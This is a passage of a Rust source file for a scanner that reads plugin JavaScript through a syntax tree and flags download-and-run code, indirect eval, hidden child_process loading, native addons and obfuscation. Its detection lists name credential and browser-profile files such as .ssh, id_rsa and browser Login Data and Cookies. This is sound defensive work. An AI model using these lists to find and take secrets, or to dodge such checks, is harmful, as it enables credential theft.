//! Layer 6: patterns in JavaScript source, read from a real syntax tree (oxc), not from text.
//!
//! The principle of the design: a pattern that has almost no honest use in a plugin (download then run,
//! a native addon, `eval` of network or encoded data, a hidden way to reach `child_process`) is `block`. A
//! pattern with honest uses (spawning `ffmpeg`, naming a host) is not a finding but a recorded capability, and
//! only a growth of the capabilities calls a human (see `capability.rs`).
//!
//! The rules fail closed. Whatever the scan cannot be sure of is a `review` finding and is never clean: a file
//! that does not parse, `require(x)` and `import(x)` with a name that is not a constant, `eval` and `Function`
//! reached any way but a direct call with a literal (`(0, eval)(x)`, `globalThis.eval(x)`, `const e = eval`,
//! `f.constructor(x)`), `require` used as a value, the global object used as a value, a loader that is not
//! known. Strings are folded first, so `['child', 'process'].join('_')` is read as `child_process`.

use std::collections::BTreeSet;

use oxc_allocator::Allocator;
use oxc_ast::ast::{
    Argument, BinaryOperator, BindingIdentifier, BindingPatternKind, CallExpression, ComputedMemberExpression,
    ExportAllDeclaration, ExportNamedDeclaration, Expression, ForInStatement, IdentifierReference, ImportDeclaration,
    ImportExpression, NewExpression, ObjectPropertyKind, SpreadElement, StaticMemberExpression, StringLiteral,
    TemplateLiteral, UnaryExpression, UnaryOperator, VariableDeclarator,
};
use oxc_ast_visit::{Visit, walk};
use oxc_parser::Parser;
use oxc_span::SourceType;

use crate::finding::{Class, Finding};
use crate::fold::{base64_decode, fold, fold_template, percent_decode};
use crate::host::{Host, classify};

const MAX_PER_CODE_AND_FILE: usize = 5;
/// The parser recurses on nesting. This much stack per byte of source is more than the deepest construct needs
/// (measured, debug build, about 2 KiB per level and a level is at least one byte).
const STACK_PER_BYTE: usize = 4096;
const MIN_STACK: usize = 64 * 1024 * 1024;
const MAX_NESTED_DEPTH: u8 = 3;

const NODE_NET_RAW: [&str; 8] = ["net", "tls", "dgram", "dns", "dns/promises", "http2", "ws", "websocket"];
const NODE_NET_HTTP: [&str; 11] =
    ["http", "https", "undici", "node-fetch", "axios", "got", "superagent", "request", "needle", "ky", "cross-fetch"];
const SPAWN_MODULES: [&str; 3] = ["child_process", "worker_threads", "cluster"];
/// Modules that run or load code: a name built from pieces that spells one of these is `block`.
const HIDDEN_MODULES: [&str; 9] =
    ["child_process", "vm", "module", "worker_threads", "cluster", "inspector", "repl", "v8", "wasi"];
/// Modules that reach into the loader or the engine: using them at all is `review`.
const ENGINE_MODULES: [&str; 6] = ["module", "v8", "inspector", "repl", "wasi", "vm"];
const SPAWN_CALLS: [&str; 7] = ["exec", "execSync", "execFile", "execFileSync", "spawn", "spawnSync", "fork"];
const FS_READS: [&str; 7] =
    ["readFile", "readFileSync", "createReadStream", "readdir", "readdirSync", "opendir", "readlink"];
const FS_WRITES: [&str; 14] = [
    "writeFile",
    "writeFileSync",
    "appendFile",
    "appendFileSync",
    "createWriteStream",
    "mkdir",
    "mkdirSync",
    "rm",
    "rmSync",
    "unlink",
    "unlinkSync",
    "rename",
    "copyFile",
    "symlink",
];
const FS_CHMOD: [&str; 4] = ["chmod", "chmodSync", "fchmod", "lchmod"];
const VM_RUN: [&str; 4] = ["runInContext", "runInNewContext", "runInThisContext", "compileFunction"];
const HIDDEN_EXEC_STRINGS: [&str; 10] =
    ["eval", "ev", "child_process", "child", "process", "spawn", "exec", "Function", "constructor", "require"];
const GLOBALS: [&str; 2] = ["globalThis", "global"];
const OUTSIDE_ROOTS: [&str; 6] = ["/etc/", "/proc/", "/sys/", "/root/", "/home/", "/Users/"];
const SYSTEM_ROOTS: [&str; 7] = ["/usr/", "/var/", "/bin/", "/sbin/", "/opt/", "/Applications/", "/System/"];
/// Path segments that name credentials or a browser profile wherever they are.
const SENSITIVE_SEGMENTS: [&str; 8] =
    [".ssh", ".aws", ".gnupg", ".kube", "Keychains", ".mozilla", "google-chrome", "BraveSoftware"];
/// Names of files that are credentials only inside a path (`Cookies` alone is a header, `id_rsa` a test name).
const SENSITIVE_IN_PATH: [&str; 9] = [
    "Login Data",
    "Cookies",
    "Local State",
    "Web Data",
    "id_rsa",
    "id_ed25519",
    "logins.json",
    "key4.db",
    "cookies.sqlite",
];
const IGNORED_HOSTS: [&str; 10] = [
    "localhost",
    "example.com",
    "example.org",
    "example.net",
    "w3.org",
    "json-schema.org",
    "schemas.openxmlformats.org",
    "schema.org",
    "xmlns.com",
    "purl.org",
];

/// What one source file does.
#[derive(Debug, Default)]
pub(crate) struct FileScan {
    /// Capability kinds seen (`net.http`, ...).
    pub observed: BTreeSet<&'static str>,
    /// Registered domains (and IP addresses) named by URLs.
    pub domains: BTreeSet<String>,
    /// `process.env.NAME` names read.
    pub env_names: BTreeSet<String>,
    /// The file uses the secrets of the request context.
    pub uses_secrets: bool,
    /// The file handles file values (`$file`, `$file_out`, `fileOut`).
    pub uses_files: bool,
    /// The file writes a file at a path outside the plugin's own directories.
    pub writes_outside: bool,
    /// The file could not be read to its end.
    pub incomplete: bool,
    /// Findings, located in the file.
    pub findings: Vec<Finding>,
    /// Short string constants of the file: how other files and archive entries are named.
    pub mentions: BTreeSet<String>,
    /// The file loads a module by a name that is not a constant.
    pub dynamic_import: bool,
}

/// Scans one JavaScript file. `path` is the path inside the plugin directory.
pub(crate) fn scan_file(path: &str, data: &[u8], max_bytes: u64) -> FileScan {
    if data.len() as u64 > max_bytes {
        return failed(
            path,
            "code.too_large",
            format!("is {} bytes, more than the {max_bytes} the code rules read, so it was not analysed", data.len()),
        );
    }
    let text = String::from_utf8_lossy(data);
    let stack = MIN_STACK.max(data.len().saturating_mul(STACK_PER_BYTE));
    let outcome = std::thread::scope(|scope| {
        std::thread::Builder::new()
            .stack_size(stack)
            .spawn_scoped(scope, || analyse(path, &text, 0, SourceKind::of(path)))
            .map(std::thread::ScopedJoinHandle::join)
    });
    match outcome {
        Ok(Ok(scan)) => scan,
        Ok(Err(_)) => failed(path, "code.unparsed", "made the parser fail, so what it does is not known".to_owned()),
        Err(_) => failed(path, "code.too_large", "could not be read: no thread for the parser".to_owned()),
    }
}

fn failed(path: &str, code: &'static str, what: String) -> FileScan {
    let mut scan = FileScan { incomplete: true, ..FileScan::default() };
    scan.findings.push(Finding::new(code, Class::Review, format!("`{path}` {what}")).at(path, None));
    scan
}

#[derive(Clone, Copy)]
enum SourceKind {
    Module,
    Script,
    Other(SourceTypeChoice),
}

#[derive(Clone, Copy)]
enum SourceTypeChoice {
    Unambiguous,
    FromPath,
}

impl SourceKind {
    fn of(path: &str) -> Self {
        match crate::files::extension(path).as_str() {
            "mjs" => Self::Module,
            "cjs" => Self::Script,
            "ts" | "mts" | "cts" | "tsx" | "jsx" => Self::Other(SourceTypeChoice::FromPath),
            _ => Self::Other(SourceTypeChoice::Unambiguous),
        }
    }

    fn source_type(self, path: &str) -> SourceType {
        match self {
            Self::Module => SourceType::mjs(),
            Self::Script => SourceType::cjs(),
            Self::Other(SourceTypeChoice::FromPath) => {
                SourceType::from_path(path).unwrap_or_else(|_| SourceType::unambiguous())
            }
            Self::Other(SourceTypeChoice::Unambiguous) => SourceType::unambiguous(),
        }
    }
}

/// Parses and analyses `source`. `nested` counts the `data:` modules that led here.
fn analyse(path: &str, source: &str, nested: u8, kind: SourceKind) -> FileScan {
    let allocator = Allocator::default();
    let parsed = Parser::new(&allocator, source, kind.source_type(path)).parse();
    let mut rules = Rules::new(path, source, nested);
    if parsed.panicked || !parsed.errors.is_empty() {
        let why = parsed.errors.first().map_or_else(String::new, |error| format!(": {}", error.message));
        rules.out.incomplete = true;
        rules.push(
            "code.unparsed",
            Class::Review,
            None,
            format!("does not parse as JavaScript{why}, so what it does is not fully known"),
        );
    }
    rules.visit_program(&parsed.program);
    rules.finish();
    rules.out
}

#[derive(Default)]
struct Flags {
    net: bool,
    eval_nonliteral: bool,
    eval_line: u32,
    write: bool,
    chmod: bool,
    spawn: bool,
    decoder: bool,
    char_codes: bool,
    console: bool,
}

struct SpawnCall {
    name: String,
    line: u32,
    shell_from_input: bool,
    /// The literal command downloads something and runs it (`curl ... | sh`).
    download_and_run: bool,
}

struct FsCall {
    name: String,
    line: u32,
    first_literal: Option<String>,
}

struct Rules {
    path: String,
    line_starts: Vec<usize>,
    out: FileScan,
    counts: Vec<(&'static str, usize)>,
    modules: BTreeSet<String>,
    spawn_calls: Vec<SpawnCall>,
    fs_calls: Vec<FsCall>,
    sensitive_line: Option<u32>,
    hex_idents: usize,
    env_enumerating: u32,
    flags: Flags,
    nested: u8,
}

impl Rules {
    fn new(path: &str, source: &str, nested: u8) -> Self {
        let mut line_starts = vec![0];
        line_starts.extend(source.bytes().enumerate().filter(|(_, byte)| *byte == b'\n').map(|(at, _)| at + 1));
        Self {
            path: path.to_owned(),
            line_starts,
            out: FileScan::default(),
            counts: Vec::new(),
            modules: BTreeSet::new(),
            spawn_calls: Vec::new(),
            fs_calls: Vec::new(),
            sensitive_line: None,
            hex_idents: 0,
            env_enumerating: 0,
            flags: Flags::default(),
            nested,
        }
    }

    fn line(&self, offset: u32) -> u32 {
        let at = self.line_starts.partition_point(|start| *start <= offset as usize);
        u32::try_from(at).unwrap_or(u32::MAX)
    }

    fn push(&mut self, code: &'static str, class: Class, line: Option<u32>, message: String) {
        match self.counts.iter_mut().find(|entry| entry.0 == code) {
            Some(entry) if entry.1 >= MAX_PER_CODE_AND_FILE => return,
            Some(entry) => entry.1 += 1,
            None => self.counts.push((code, 1)),
        }
        self.out.findings.push(Finding::new(code, class, message).at(&self.path, line));
    }

    /// `eval` and `Function` in any way that is not a direct call with a literal.
    fn eval_like(&mut self, what: &str, line: u32, encoded: bool) {
        self.out.observed.insert("dynamic.eval");
        self.flags.eval_nonliteral = true;
        self.flags.eval_line = line;
        if encoded {
            self.push(
                "code.eval",
                Class::Block,
                Some(line),
                format!("{what} runs code taken from the network or decoded from base64 or hex"),
            );
        } else {
            self.push("code.eval", Class::Review, Some(line), format!("{what} runs code that is not a literal"));
        }
    }

    fn eval_call(&mut self, what: &str, arguments: &[Argument<'_>], line: u32) {
        let plain_literal = |argument: &Argument<'_>| {
            matches!(argument.as_expression().map(Expression::get_inner_expression), Some(Expression::StringLiteral(_)))
                || matches!(argument.as_expression().map(Expression::get_inner_expression), Some(Expression::TemplateLiteral(template)) if template.expressions.is_empty())
        };
        if !arguments.is_empty() && arguments.iter().all(plain_literal) {
            return;
        }
        let mut probe = Probe::default();
        for argument in arguments {
            probe.visit_argument(argument);
        }
        self.eval_like(what, line, probe.encoded);
    }

    fn dynamic_load(&mut self, what: &str, line: u32, hidden: bool) {
        self.out.dynamic_import = true;
        self.out.observed.insert("dynamic.require");
        if hidden {
            self.push(
                "code.dynamic_require",
                Class::Block,
                Some(line),
                format!("{what} builds the name of `child_process` or `eval` from pieces"),
            );
        } else {
            self.push(
                "code.dynamic_require",
                Class::Review,
                Some(line),
                format!("{what} loads a module whose name is not a constant, so what it loads cannot be known"),
            );
        }
    }

    fn indirect(&mut self, what: &str, line: u32) {
        self.out.observed.insert("dynamic.require");
        self.out.dynamic_import = true;
        self.push(
            "code.dynamic_require",
            Class::Review,
            Some(line),
            format!("{what}, a way to reach `require` or `eval` that cannot be followed"),
        );
    }

    /// A reference to a name by itself (not as the object of a member access and not as a direct call).
    fn ident_value(&mut self, name: &str, line: u32) {
        if name.starts_with("_0x") && name.len() >= 6 && name.bytes().skip(3).all(|byte| byte.is_ascii_hexdigit()) {
            self.hex_idents += 1;
        }
        match name {
            "eval" | "Function" => {
                self.eval_like(&format!("`{name}` used without a direct call (an indirect eval)"), line, false);
            }
            "require" => self.indirect("`require` used as a value", line),
            "globalThis" | "global" => self.indirect(&format!("`{name}` used as a value"), line),
            "process" => self.indirect("`process` used as a value", line),
            "fetch" | "XMLHttpRequest" => self.net("net.http"),
            "WebSocket" | "EventSource" => self.net("net.raw"),
            "Worker" | "SharedWorker" => {
                self.out.observed.insert("proc.spawn");
            }
            "WebAssembly" => {
                self.out.observed.insert("dynamic.eval");
                self.push(
                    "code.eval",
                    Class::Review,
                    Some(line),
                    "`WebAssembly` runs compiled code the scan cannot read".to_owned(),
                );
            }
            "atob" => self.flags.decoder = true,
            "fromCharCode" | "parseInt" => self.flags.char_codes = true,
            "secrets" => self.out.uses_secrets = true,
            "fileOut" => self.out.uses_files = true,
            _ => {}
        }
    }

    fn net(&mut self, kind: &'static str) {
        self.out.observed.insert(kind);
        self.flags.net = true;
    }

    /// `object.property`, where `property` is a name that is dangerous on any object.
    fn property(&mut self, property: &str, line: u32) {
        match property {
            "eval" | "Function" => {
                self.eval_like(&format!("`.{property}` used without a direct call (an indirect eval)"), line, false);
            }
            "require" | "mainModule" | "_load" | "createRequire" | "_resolveFilename" => {
                self.indirect(&format!("`.{property}` loads modules"), line);
            }
            "binding" | "_linkedBinding" => {
                self.out.observed.insert("native");
                self.push(
                    "code.exec",
                    Class::Review,
                    Some(line),
                    format!("`.{property}` reaches the internals of Node"),
                );
            }
            "dlopen" => {
                self.out.observed.insert("native");
                self.push("code.native", Class::Block, Some(line), "`.dlopen` loads a native addon".to_owned());
            }
            "secrets" => self.out.uses_secrets = true,
            "fromCharCode" | "charCodeAt" => self.flags.char_codes = true,
            _ => {}
        }
    }

    /// `process.env.NAME` (`Some`), or `process.env` alone (`None`).
    fn env(&mut self, name: Option<&str>, line: u32) {
        match name {
            Some(name) => {
                self.out.observed.insert("env.read");
                self.out.env_names.insert(name.to_owned());
            }
            None => {
                self.out.observed.insert("env.enum");
                let (class, what) = if self.env_enumerating > 0 {
                    (Class::Review, "lists all environment variables (`process.env` copied or iterated)")
                } else {
                    (Class::Info, "passes all of `process.env` on as a value")
                };
                self.push("code.env_enum", class, Some(line), what.to_owned());
            }
        }
    }

    fn module_spec(&mut self, spec: &str, line: u32, folded: bool) {
        self.out.mentions.insert(spec.chars().take(300).collect());
        let module = spec.strip_prefix("node:").unwrap_or(spec);
        if folded && HIDDEN_MODULES.contains(&module) {
            self.dynamic_load("a module name", line, true);
        }
        if spec.starts_with("data:") {
            self.data_url(spec, line);
            return;
        }
        if spec.starts_with("http:") || spec.starts_with("https:") {
            self.net("net.http");
            self.flags.eval_nonliteral = true;
            self.flags.eval_line = line;
            self.push(
                "code.download_exec",
                Class::Block,
                Some(line),
                format!("imports a module from the network (`{}`)", shorten(spec)),
            );
            return;
        }
        if module.ends_with(".node") {
            self.out.observed.insert("native");
            self.push("code.native", Class::Block, Some(line), format!("`{}` loads a native addon", shorten(module)));
            return;
        }
        if module.starts_with("./")
            || module.starts_with("../")
            || module.starts_with("file:")
            || module.starts_with('/')
        {
            if module.starts_with('/') {
                self.out.observed.insert("fs.outside");
                self.push(
                    "code.fs_outside",
                    Class::Review,
                    Some(line),
                    format!("loads `{}` from outside the plugin", shorten(module)),
                );
            }
            return;
        }
        self.modules.insert(module.to_owned());
        if SPAWN_MODULES.contains(&module) {
            self.out.observed.insert("proc.spawn");
        }
        if NODE_NET_RAW.contains(&module) {
            self.net("net.raw");
        }
        if NODE_NET_HTTP.contains(&module) {
            self.net("net.http");
        }
        if module == "process" {
            self.out.observed.insert("env.enum");
        }
        if ENGINE_MODULES.contains(&module) && module != "vm" {
            self.out.observed.insert("dynamic.require");
            self.push(
                "code.dynamic_require",
                Class::Review,
                Some(line),
                format!("loads `{module}`, which reaches into the module loader or the engine"),
            );
        }
        if module.ends_with(".node") || module == "bindings" || module == "node-gyp-build" {
            self.out.observed.insert("native");
            if module.ends_with(".node") {
                self.push("code.native", Class::Block, Some(line), format!("`{module}` loads a native addon"));
            }
        }
    }

    /// A `data:` module is code written in the string: it is read as a file of its own.
    fn data_url(&mut self, spec: &str, line: u32) {
        let Some((head, body)) = spec.strip_prefix("data:").and_then(|rest| rest.split_once(',')) else {
            self.dynamic_load("a `data:` module", line, false);
            return;
        };
        let decoded = if head.ends_with(";base64") {
            base64_decode(body).map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
        } else {
            percent_decode(body)
        };
        let javascript = head.is_empty() || head.contains("javascript") || head.contains("ecmascript");
        match decoded {
            Some(code) if javascript && self.nested < MAX_NESTED_DEPTH => {
                let nested = analyse(&self.path, &code, self.nested + 1, SourceKind::Module);
                self.merge(nested, line);
            }
            Some(_) if !javascript => {}
            _ => self.dynamic_load("a `data:` module", line, false),
        }
    }

    /// Takes what a nested source found, located at `line` of this file.
    fn merge(&mut self, nested: FileScan, line: u32) {
        let nested_net = nested.observed_net();
        self.out.observed.extend(nested.observed);
        self.out.domains.extend(nested.domains);
        self.out.env_names.extend(nested.env_names);
        self.out.mentions.extend(nested.mentions);
        self.out.uses_secrets |= nested.uses_secrets;
        self.out.uses_files |= nested.uses_files;
        self.out.incomplete |= nested.incomplete;
        self.out.dynamic_import |= nested.dynamic_import;
        if nested_net {
            self.flags.net = true;
        }
        if nested.findings.iter().any(|finding| finding.code == "code.eval") {
            self.flags.eval_nonliteral = true;
            self.flags.eval_line = line;
        }
        for mut finding in nested.findings {
            finding.line = Some(line);
            finding.message = format!("(in a `data:` module) {}", finding.message);
            self.out.findings.push(finding);
        }
    }

    fn on_require(&mut self, arguments: &[Argument<'_>], line: u32) {
        let Some(first) = arguments.first().and_then(Argument::as_expression) else {
            self.dynamic_load("`require(...)`", line, false);
            return;
        };
        self.load(first, "`require(...)`", line);
    }

    fn load(&mut self, expression: &Expression<'_>, what: &str, line: u32) {
        match expression.get_inner_expression() {
            Expression::StringLiteral(literal) => self.module_spec(literal.value.as_str(), line, false),
            other => match fold(other) {
                Some(spec) => {
                    self.module_spec(&spec, line, true);
                    self.push(
                        "code.dynamic_require",
                        Class::Review,
                        Some(line),
                        format!("{what} builds its module name from pieces (`{}`)", shorten(&spec)),
                    );
                }
                None => {
                    let mut probe = Probe::default();
                    probe.visit_expression(other);
                    let hidden = probe.strings.iter().any(|text| HIDDEN_EXEC_STRINGS.contains(&text.as_str()));
                    self.dynamic_load(what, line, hidden);
                }
            },
        }
    }

    fn on_string(&mut self, text: &str, line: u32) {
        if text.len() <= 300 && !text.is_empty() {
            self.out.mentions.insert(text.to_owned());
        }
        if text.starts_with("$file") {
            self.out.uses_files = true;
        }
        if text == "base64" {
            self.flags.decoder = true;
        }
        self.hosts(text, line);
        self.paths(text, line);
        self.embedded_binary(text, line);
    }

    /// A long base64 string whose first bytes are an executable.
    fn embedded_binary(&mut self, text: &str, line: u32) {
        if text.len() < 64
            || !text.bytes().take(700).all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'='))
        {
            return;
        }
        let head: String = text.chars().take(700).collect();
        if let Some(bytes) = base64_decode(&head)
            && let Some(kind) = crate::files::binary_kind(&bytes)
        {
            self.push("file.binary", Class::Block, Some(line), format!("a base64 string holds {kind}"));
        }
    }

    fn paths(&mut self, text: &str, line: u32) {
        // A URL is a host, not a file: `https://x.aws.cloud/...` does not name `.aws`.
        if text.contains("://") || text.len() >= 300 {
            return;
        }
        let sensitive = is_sensitive_path(text);
        let outside = OUTSIDE_ROOTS.iter().any(|root| text.starts_with(root))
            || text.starts_with("~/")
            || text == "~"
            || text.contains("AppData")
            || text.contains("Library/Keychains")
            || is_windows_drive(text);
        let system = SYSTEM_ROOTS.iter().any(|root| text.starts_with(root));
        if sensitive || outside {
            self.out.observed.insert("fs.outside");
            if sensitive {
                self.sensitive_line.get_or_insert(line);
            }
            let what = if sensitive { "a credential or browser profile location" } else { "a path outside the plugin" };
            self.push("code.fs_outside", Class::Review, Some(line), format!("names {what} (`{}`)", shorten(text)));
        } else if system {
            self.out.observed.insert("fs.outside");
            self.push("code.fs_outside", Class::Info, Some(line), format!("names a system path (`{}`)", shorten(text)));
        }
    }

    fn hosts(&mut self, text: &str, line: u32) {
        let mut rest = text;
        while let Some(at) = rest.find("://") {
            let scheme_start =
                rest.get(..at).unwrap_or("").rfind(|ch: char| !ch.is_ascii_alphabetic()).map_or(0, |p| p + 1);
            let scheme = rest.get(scheme_start..at).unwrap_or("").to_ascii_lowercase();
            let after = rest.get(at + 3..).unwrap_or("");
            rest = after;
            if !matches!(scheme.as_str(), "http" | "https" | "ws" | "wss" | "ftp") {
                continue;
            }
            let raw = after.split(['/', '?', '#', ' ', '"', '\'', '\\']).next().unwrap_or("");
            let Some(host) = classify(raw) else { continue };
            let kind = if scheme.starts_with("ws") { "net.raw" } else { "net.http" };
            match host {
                Host::Name(domain) => {
                    if IGNORED_HOSTS
                        .iter()
                        .any(|ignored| domain == *ignored || domain.ends_with(&format!(".{ignored}")))
                        || !domain.contains('.')
                    {
                        continue;
                    }
                    self.net(kind);
                    self.out.domains.insert(domain);
                }
                Host::Ip { text, public } => {
                    if !public {
                        continue;
                    }
                    self.net(kind);
                    self.push(
                        "code.net_host",
                        Class::Review,
                        Some(line),
                        format!("talks to the IP address {text} instead of a named host"),
                    );
                    self.out.domains.insert(text);
                }
                Host::NonAscii(name) => {
                    self.net(kind);
                    self.push(
                        "code.net_host",
                        Class::Review,
                        Some(line),
                        format!("talks to a host whose name has characters outside ASCII (`{}`)", shorten(&name)),
                    );
                    self.out.domains.insert(name);
                }
            }
        }
    }

    /// The patterns that need the whole file.
    fn finish(&mut self) {
        let modules = std::mem::take(&mut self.modules);
        let has_spawn_module = SPAWN_MODULES.iter().any(|module| modules.contains(*module));
        let has_fs = modules.contains("fs") || modules.contains("fs/promises") || modules.contains("fs-extra");
        for call in std::mem::take(&mut self.spawn_calls) {
            if !has_spawn_module {
                continue;
            }
            self.out.observed.insert("proc.spawn");
            self.flags.spawn = true;
            if call.download_and_run {
                self.push(
                    "code.download_exec",
                    Class::Block,
                    Some(call.line),
                    format!("`{}` runs a shell command that downloads something and runs it", call.name),
                );
            }
            if call.shell_from_input {
                self.push(
                    "code.exec",
                    Class::Review,
                    Some(call.line),
                    format!("`{}` runs a shell command that is built from input", call.name),
                );
            }
        }
        for call in std::mem::take(&mut self.fs_calls) {
            if !has_fs {
                continue;
            }
            if FS_READS.contains(&call.name.as_str()) {
                self.out.observed.insert("fs.read");
            } else if FS_CHMOD.contains(&call.name.as_str()) {
                self.flags.chmod = true;
            } else {
                self.out.observed.insert("fs.write");
                self.flags.write = true;
                if let Some(target) = call.first_literal
                    && (target.starts_with('/') || target.starts_with("~/") || target.starts_with(".."))
                    && !target.starts_with("/tmp/")
                {
                    self.out.writes_outside = true;
                    self.out.observed.insert("fs.outside");
                    self.push(
                        "perm.write_outside",
                        Class::Review,
                        Some(call.line),
                        format!("writes `{target}`, outside the plugin's output and temporary directories"),
                    );
                }
            }
        }
        let net = self.flags.net || self.out.observed.contains("net.http") || self.out.observed.contains("net.raw");
        if net && self.flags.eval_nonliteral {
            self.push(
                "code.download_exec",
                Class::Block,
                Some(self.flags.eval_line),
                "the file talks to the network and runs code that is not a literal (`eval`, `Function`, `vm`, an import from a URL)".to_owned(),
            );
        }
        if self.flags.write && self.flags.chmod && self.flags.spawn {
            let class = if net { Class::Block } else { Class::Review };
            let what = if net { "talks to the network, " } else { "" };
            self.push(
                "code.download_exec",
                class,
                None,
                format!("the file {what}writes a file, makes it executable and runs a program"),
            );
        }
        if let Some(line) = self.sensitive_line.filter(|_| net) {
            self.push(
                "code.fs_outside",
                Class::Block,
                Some(line),
                "the file names a credential or browser profile location and talks to the network".to_owned(),
            );
        }
        if self.hex_idents >= 20 {
            let decoder = self.flags.decoder || self.flags.char_codes;
            let class = if decoder { Class::Block } else { Class::Review };
            self.push(
                "code.obfuscated",
                class,
                None,
                format!(
                    "{} identifiers look generated (`_0x...`){}",
                    self.hex_idents,
                    if decoder { " next to a string decoder" } else { "" }
                ),
            );
        }
        if self.flags.console && self.nested == 0 {
            self.push(
                "code.stdout",
                Class::Info,
                None,
                "writes to stdout, which carries the plugin protocol".to_owned(),
            );
        }
    }

    /// `object.property` (or `object["property"]`), the object being a plain name.
    fn named_member(&mut self, object: &str, property: &str, line: u32, span_start: u32) {
        let _ = span_start;
        if GLOBALS.contains(&object) {
            // `globalThis.fetch` is `fetch`.
            self.ident_value(property, line);
            return;
        }
        match object {
            "process" => match property {
                "env" => self.env(None, line),
                other => self.property(other, line),
            },
            "require" if matches!(property, "resolve" | "main" | "cache" | "extensions") => {}
            "require" => self.indirect("`require` used as a value", line),
            "console" => {
                if matches!(property, "log" | "info") {
                    self.flags.console = true;
                }
            }
            _ => {
                self.property(property, line);
                if object.starts_with("_0x") {
                    self.hex_idents += 1;
                }
            }
        }
    }

    /// `os.homedir()`: the home directory of the user is outside the plugin.
    fn homedir(&mut self, name: &str, line: u32) {
        if name == "homedir" {
            self.out.observed.insert("fs.outside");
            self.push(
                "code.fs_outside",
                Class::Review,
                Some(line),
                "reads the home directory of the user (`os.homedir()`)".to_owned(),
            );
        }
    }

    fn record_call(&mut self, name: &str, arguments: &[Argument<'_>], line: u32) {
        if SPAWN_CALLS.contains(&name) {
            let first = arguments.first().and_then(Argument::as_expression);
            let literal = first.is_some_and(|expression| fold(expression).is_some());
            let shell_command = matches!(name, "exec" | "execSync") && !literal;
            let shell_option = arguments.iter().any(has_shell_true);
            let download_and_run = first.and_then(fold).is_some_and(|command| {
                let (downloads, runs) = crate::deps::download_and_run(&command);
                downloads && runs
            });
            self.spawn_calls.push(SpawnCall {
                name: name.to_owned(),
                line,
                shell_from_input: shell_command || shell_option,
                download_and_run,
            });
        } else if FS_READS.contains(&name) || FS_WRITES.contains(&name) || FS_CHMOD.contains(&name) {
            let first_literal = arguments.first().and_then(Argument::as_expression).and_then(fold);
            self.fs_calls.push(FsCall { name: name.to_owned(), line, first_literal });
        } else if VM_RUN.contains(&name) {
            self.eval_call(&format!("`{name}`"), arguments, line);
        }
    }
}

impl FileScan {
    fn observed_net(&self) -> bool {
        self.observed.contains("net.http") || self.observed.contains("net.raw")
    }
}

fn has_shell_true(argument: &Argument<'_>) -> bool {
    let Argument::ObjectExpression(object) = argument else { return false };
    object.properties.iter().any(|property| match property {
        ObjectPropertyKind::ObjectProperty(property) => {
            property.key.is_specific_id("shell")
                && matches!(&property.value, Expression::BooleanLiteral(value) if value.value)
        }
        ObjectPropertyKind::SpreadProperty(_) => false,
    })
}

/// Collects the identifiers and strings under an expression.
#[derive(Default)]
struct Probe {
    encoded: bool,
    strings: Vec<String>,
}

impl<'a> Visit<'a> for Probe {
    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        if matches!(it.name.as_str(), "atob" | "fetch" | "http" | "https" | "response" | "res") {
            self.encoded = true;
        }
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        if matches!(it.value.as_str(), "base64" | "hex") {
            self.encoded = true;
        }
        if self.strings.len() < 64 {
            self.strings.push(it.value.as_str().to_owned());
        }
    }
}

impl<'a> Visit<'a> for Rules {
    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        let line = self.line(it.span.start);
        self.ident_value(it.name.as_str(), line);
    }

    fn visit_binding_identifier(&mut self, it: &BindingIdentifier<'a>) {
        let name = it.name.as_str();
        if name.starts_with("_0x") && name.len() >= 6 && name.bytes().skip(3).all(|byte| byte.is_ascii_hexdigit()) {
            self.hex_idents += 1;
        }
        match name {
            "secrets" => self.out.uses_secrets = true,
            "fileOut" => self.out.uses_files = true,
            _ => {}
        }
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        let line = self.line(it.span.start);
        self.on_string(it.value.as_str(), line);
    }

    fn visit_template_literal(&mut self, it: &TemplateLiteral<'a>) {
        let line = self.line(it.span.start);
        for quasi in &it.quasis {
            if let Some(cooked) = &quasi.value.cooked {
                self.on_string(cooked.as_str(), line);
            }
        }
        if !it.expressions.is_empty()
            && let Some(whole) = fold_template(it)
        {
            self.on_string(&whole, line);
        }
        walk::walk_template_literal(self, it);
    }

    fn visit_binary_expression(&mut self, it: &oxc_ast::ast::BinaryExpression<'a>) {
        if it.operator != BinaryOperator::Addition {
            walk::walk_binary_expression(self, it);
            return;
        }
        // A chain `a + b + c + ...` is read iteratively: it can be a million terms long.
        let mut operands: Vec<&Expression<'a>> = vec![&it.right];
        let mut left = &it.left;
        while let Expression::BinaryExpression(inner) = left.without_parentheses() {
            if inner.operator != BinaryOperator::Addition {
                break;
            }
            operands.push(&inner.right);
            left = &inner.left;
        }
        operands.push(left);
        operands.reverse();
        let line = self.line(it.span.start);
        let mut merged = String::new();
        let mut parts = 0;
        for operand in &operands {
            match fold(operand) {
                Some(text) if merged.len() + text.len() <= 64 * 1024 => {
                    merged.push_str(&text);
                    parts += 1;
                }
                _ => {
                    if parts >= 2 {
                        self.on_string(&merged, line);
                    }
                    merged.clear();
                    parts = 0;
                }
            }
        }
        if parts >= 2 {
            self.on_string(&merged, line);
        }
        for operand in operands {
            self.visit_expression(operand);
        }
    }

    fn visit_unary_expression(&mut self, it: &UnaryExpression<'a>) {
        if it.operator == UnaryOperator::Typeof
            && matches!(it.argument.without_parentheses(), Expression::Identifier(_))
        {
            return;
        }
        walk::walk_unary_expression(self, it);
    }

    fn visit_spread_element(&mut self, it: &SpreadElement<'a>) {
        self.env_enumerating += 1;
        walk::walk_spread_element(self, it);
        self.env_enumerating -= 1;
    }

    fn visit_for_in_statement(&mut self, it: &ForInStatement<'a>) {
        self.env_enumerating += 1;
        walk::walk_for_in_statement(self, it);
        self.env_enumerating -= 1;
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        let line = self.line(it.span.start);
        if let (BindingPatternKind::ObjectPattern(pattern), Some(init)) = (&it.id.kind, &it.init) {
            let source = destructured_source(init);
            if let Some(source) = source {
                for property in &pattern.properties {
                    let Some(name) = property.key.static_name() else { continue };
                    match source {
                        Source::Env => {
                            self.out.observed.insert("env.read");
                            self.out.env_names.insert(name.into_owned());
                        }
                        Source::Process => self.named_member("process", &name, line, 0),
                        Source::Global => self.ident_value(&name, line),
                    }
                }
                if pattern.rest.is_some() {
                    let rest_line = line;
